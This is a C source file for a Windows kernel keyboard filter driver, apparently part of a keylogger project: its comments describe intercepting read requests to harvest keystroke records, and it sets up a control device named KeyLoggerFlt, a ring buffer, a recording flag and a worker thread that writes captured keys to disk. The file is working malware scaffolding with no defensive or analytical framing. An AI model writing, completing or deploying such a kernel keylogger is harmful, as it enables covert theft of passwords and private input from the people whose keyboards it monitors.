// driver.c — DriverEntry, DriverUnload, global state.
//
// The driver attaches as an upper filter to the keyboard class via INF
// registration. AddDevice runs once per PnP keyboard arrival; the dispatch
// table forwards most IRPs unchanged and intercepts IRP_MJ_READ to harvest
// KEYBOARD_INPUT_DATA records.

#include "common.h"

// --- Globals (declared extern in common.h) -----------------------------------
PDEVICE_OBJECT  g_ControlDevice         = NULL;
volatile LONG   g_Recording             = 0;
KEVENT          g_WorkerEvent;
KEVENT          g_StopEvent;
PVOID           g_WorkerThreadObject    = NULL;
PKLOG_RING      g_Ring                  = NULL;

DRIVER_INITIALIZE   DriverEntry;
DRIVER_UNLOAD       KlogDriverUnload;

NTSTATUS
DriverEntry(
    _In_ PDRIVER_OBJECT  DriverObject,
    _In_ PUNICODE_STRING RegistryPath
)
{
    UNREFERENCED_PARAMETER(RegistryPath);

    NTSTATUS status;

    // Default every IRP to pass-through, then override the specific majors
    // we actually care about.
    for (ULONG i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; i++) {
        DriverObject->MajorFunction[i] = KlogDispatchPassThrough;
    }
    DriverObject->MajorFunction[IRP_MJ_READ]            = KlogDispatchRead;
    DriverObject->MajorFunction[IRP_MJ_PNP]             = KlogDispatchPnp;
    DriverObject->MajorFunction[IRP_MJ_POWER]           = KlogDispatchPower;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL]  = KlogDispatchIoctl;
    DriverObject->MajorFunction[IRP_MJ_CREATE]          = KlogDispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_CLOSE]           = KlogDispatchCreateClose;

    DriverObject->DriverExtension->AddDevice            = KlogAddDevice;
    DriverObject->DriverUnload                          = KlogDriverUnload;

    // Ring buffer in NonPagedPoolNx.
    status = KlogRingCreate(&g_Ring);
    if (!NT_SUCCESS(status)) {
        return status;
    }

    // Sync events:
    //   WorkerEvent = SynchronizationEvent (auto-reset). Kicked by completion
    //                 routine and IOCTL handler.
    //   StopEvent   = NotificationEvent (manual-reset). Set in DriverUnload.
    KeInitializeEvent(&g_WorkerEvent, SynchronizationEvent, FALSE);
    KeInitializeEvent(&g_StopEvent,   NotificationEvent,    FALSE);

    // Control device (\\.\KeyLoggerFlt).
    status = KlogControlDeviceCreate(DriverObject);
    if (!NT_SUCCESS(status)) {
        KlogRingDestroy(g_Ring);
        g_Ring = NULL;
        return status;
    }

    // Worker thread — runs at PASSIVE_LEVEL, drains ring, writes to disk.
    HANDLE threadHandle = NULL;
    status = PsCreateSystemThread(
        &threadHandle,
        THREAD_ALL_ACCESS,
        NULL, NULL, NULL,
        KlogWorkerThread,
        NULL
    );
    if (!NT_SUCCESS(status)) {
        KlogControlDeviceDestroy();
        KlogRingDestroy(g_Ring);
        g_Ring = NULL;
        return status;
    }

    // Hold a reference so DriverUnload can wait on the thread object.
    status = ObReferenceObjectByHandle(
        threadHandle,
        THREAD_ALL_ACCESS,
        NULL,
        KernelMode,
        &g_WorkerThreadObject,
        NULL
    );
    ZwClose(threadHandle);
    if (!NT_SUCCESS(status)) {
        // Thread is running but we can't reference it; signal stop and hope
        // it exits cleanly. Tear the rest down.
        KeSetEvent(&g_StopEvent,   IO_NO_INCREMENT, FALSE);
        KeSetEvent(&g_WorkerEvent, IO_NO_INCREMENT, FALSE);
        KlogControlDeviceDestroy();
        KlogRingDestroy(g_Ring);
        g_Ring = NULL;
        return status;
    }

    return STATUS_SUCCESS;
}

VOID
KlogDriverUnload(_In_ PDRIVER_OBJECT DriverObject)
{
    UNREFERENCED_PARAMETER(DriverObject);

    // Stop accepting new keystrokes.
    InterlockedExchange(&g_Recording, 0);

    // Tell the worker to exit and wait for it.
    KeSetEvent(&g_StopEvent,   IO_NO_INCREMENT, FALSE);
    KeSetEvent(&g_WorkerEvent, IO_NO_INCREMENT, FALSE);

    if (g_WorkerThreadObject) {
        KeWaitForSingleObject(
            g_WorkerThreadObject,
            Executive, KernelMode, FALSE, NULL
        );
        ObDereferenceObject(g_WorkerThreadObject);
        g_WorkerThreadObject = NULL;
    }

    // Tear down control device and ring buffer. Per-keyboard filter devices
    // were already removed via IRP_MN_REMOVE_DEVICE handling in filter.c.
    KlogControlDeviceDestroy();
    if (g_Ring) {
        KlogRingDestroy(g_Ring);
        g_Ring = NULL;
    }
}
